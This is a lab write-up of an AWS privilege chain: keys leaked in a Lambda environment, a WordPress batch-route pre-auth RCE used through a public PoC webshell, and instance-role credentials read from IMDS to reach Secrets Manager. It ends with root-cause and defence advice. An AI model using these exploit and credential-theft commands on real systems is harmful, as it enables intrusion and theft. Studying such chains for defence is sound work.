# Second (Medium) - AWS credential chain into a WordPress pre-auth RCE

**HackSmarter lab:** https://www.hacksmarter.org/courses/32a677fd-323b-4236-ae70-3cda82d9c0b4/take

> **Chain:** a low-privileged access key -> a Lambda's environment variables leak a second user's keys -> that user can `ec2:DescribeInstances` and finds a public WordPress host -> WordPress 6.9 is vulnerable to the `batch/v1` REST route-confusion pre-auth RCE (wp2shell) -> a shell on the box reads its instance role from IMDS -> that role reads the final flag from Secrets Manager.
> No VM / no VPN - you get an access key + secret. Per-deployment values (flag, account id, keys, IPs) are redacted or shown as format only.

## Hop 0 - the start user

```
$ aws sts get-caller-identity
Arn: arn:aws:iam::<acct>:user/cg-pentest-lab
```

It cannot read IAM, so probe one cheap read per service. **Lambda** answers.

## Hop 1 - a Lambda env var leaks the next identity

```
$ aws lambda list-functions                       # -> cg-log-processor-lab
$ aws lambda get-function --function-name cg-log-processor-lab
# Environment.Variables:
#   LAMBDA_MANAGER_AK = AKIA<redacted>
#   LAMBDA_MANAGER_SK = <redacted>
```

Long-term keys for a `cg-lambda-manager-lab` user, sitting in plaintext in the function's environment.

## Hop 2 - that user enumerates EC2 and finds the web host

```
$ export AWS_ACCESS_KEY_ID=AKIA<redacted> AWS_SECRET_ACCESS_KEY=<redacted>
$ aws sts get-caller-identity                      # user/cg-lambda-manager-lab
$ aws ec2 describe-instances \
    --query 'Reservations[].Instances[].{id:InstanceId,ip:PublicIpAddress,state:State.Name}'
# -> one running instance with a public IP  <ip>
```

Browsing `http://<ip>/` shows a WordPress site; the `<meta name="generator">` tag and `/wp-json/` report **WordPress 6.9**, and the `/wp-json/batch/v1` route exists.

## Hop 3 - WordPress 6.9 pre-auth RCE (wp2shell)

WordPress core 6.9.0-6.9.4 (and 7.0.0-7.0.1) is vulnerable to an unauthenticated REST batch
route-confusion chain:

- **CVE-2026-63030** - the `/wp-json/batch/v1` dispatcher builds two parallel arrays (matched handler
  per sub-request, and validation result per sub-request) and indexes both by the same offset. A
  sub-request with a path the server cannot parse (e.g. `///`) lands in one array but not the other, so
  the arrays fall out of step and a sub-request runs under a different sub-request's handler and
  permission check. Nesting the trick twice bypasses the batch method allow-list and smuggles a posts
  **collection** query param through a posts **item** route.
- **CVE-2026-60137** - that smuggled `author_exclude` param reaches `WP_Query`'s `author__not_in`,
  which the vulnerable build interpolates into a `post_author NOT IN (<value>)` SQL clause: a pre-auth
  SQL injection. Chained with a forged-row/object-cache primitive it bridges to an unauthenticated
  administrator creation, and from there an admin plugin upload gives code execution.

Fingerprint and exploit with the public PoC ([Icex0/wp2shell-poc](https://github.com/Icex0/wp2shell-poc),
Python stdlib only). First a non-destructive check, then a command shell (the no-credentials mode runs
the SQLi-to-admin bridge, uploads a token-guarded plugin webshell, and cleans up the shell and the
generated admin afterward):

```
$ python3 wp2shell.py check http://<ip>
# [+] VULNERABLE - batch route-confusion behavior detected.
# [+] SQLi confirmed - UNION fake-post read returned data.

$ python3 wp2shell.py shell http://<ip> --cmd 'id; hostname'
# uid=33(www-data) gid=33(www-data) ...
```

## Hop 4 - from the shell, read the instance role from IMDS

The WordPress box carries an instance profile. From the webshell, query IMDSv2 (token first):

```
$ python3 wp2shell.py shell http://<ip> --cmd '
    T=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
        -H "X-aws-ec2-metadata-token-ttl-seconds: 300")
    R=$(curl -s -H "X-aws-ec2-metadata-token: $T" \
        http://169.254.169.254/latest/meta-data/iam/security-credentials/)
    echo "ROLE=$R"
    curl -s -H "X-aws-ec2-metadata-token: $T" \
        http://169.254.169.254/latest/meta-data/iam/security-credentials/$R'
# ROLE=cg-ec2-role-lab
# { "AccessKeyId": "ASIA<redacted>", "SecretAccessKey": "<redacted>", "Token": "<redacted>", ... }
```

## Hop 5 - the instance role reads the flag from Secrets Manager

```
$ export AWS_ACCESS_KEY_ID=ASIA<redacted> AWS_SECRET_ACCESS_KEY=<redacted> AWS_SESSION_TOKEN=<redacted>
$ aws sts get-caller-identity          # assumed-role/cg-ec2-role-lab/<instance-id>
$ aws secretsmanager list-secrets --query 'SecretList[].Name'   # -> cg-final-flag-lab
$ aws secretsmanager get-secret-value --secret-id cg-final-flag-lab --query SecretString --output text
# HSM{<redacted - per-deployment>}
```

## Why it works / root cause

- **Plaintext keys in a Lambda environment** are readable by anyone with `lambda:GetFunction`; the chain
  starts because one identity's reach is one service wider than the last.
- **A request router that validates and dispatches on two offset-indexed arrays** can be desynced so a
  sub-request runs under the wrong handler's permission check - the pre-auth entry point. The patch
  (6.9.5 / 7.0.2) realigns the two arrays.
- **A client-controlled exclude list dropped into `NOT IN (<value>)`** is a straight SQL injection; the
  item-vs-collection schema mismatch is what lets an unvalidated collection param reach the sink.
- **IMDS returns the instance's role.** Any shell on the box yields that role's temporary credentials;
  IMDSv2 defends against SSRF, not against an interactive shell / webshell.

## Defence

- Never place credentials in Lambda environment variables; use Secrets Manager / SSM with a read scoped
  to a single secret ARN, and keep `lambda:GetFunction` and `ec2:Describe*` least-privilege.
- Update WordPress to 7.0.2 (or 6.9.5 on the 6.9 branch); until then block both `/wp-json/batch/v1` and
  the `?rest_route=/batch/v1` query form at the edge, or require auth on the batch endpoint.
- Keep the WordPress instance role minimal - it should not be able to read unrelated secrets - and alert
  when one principal enumerates several services in quick succession.
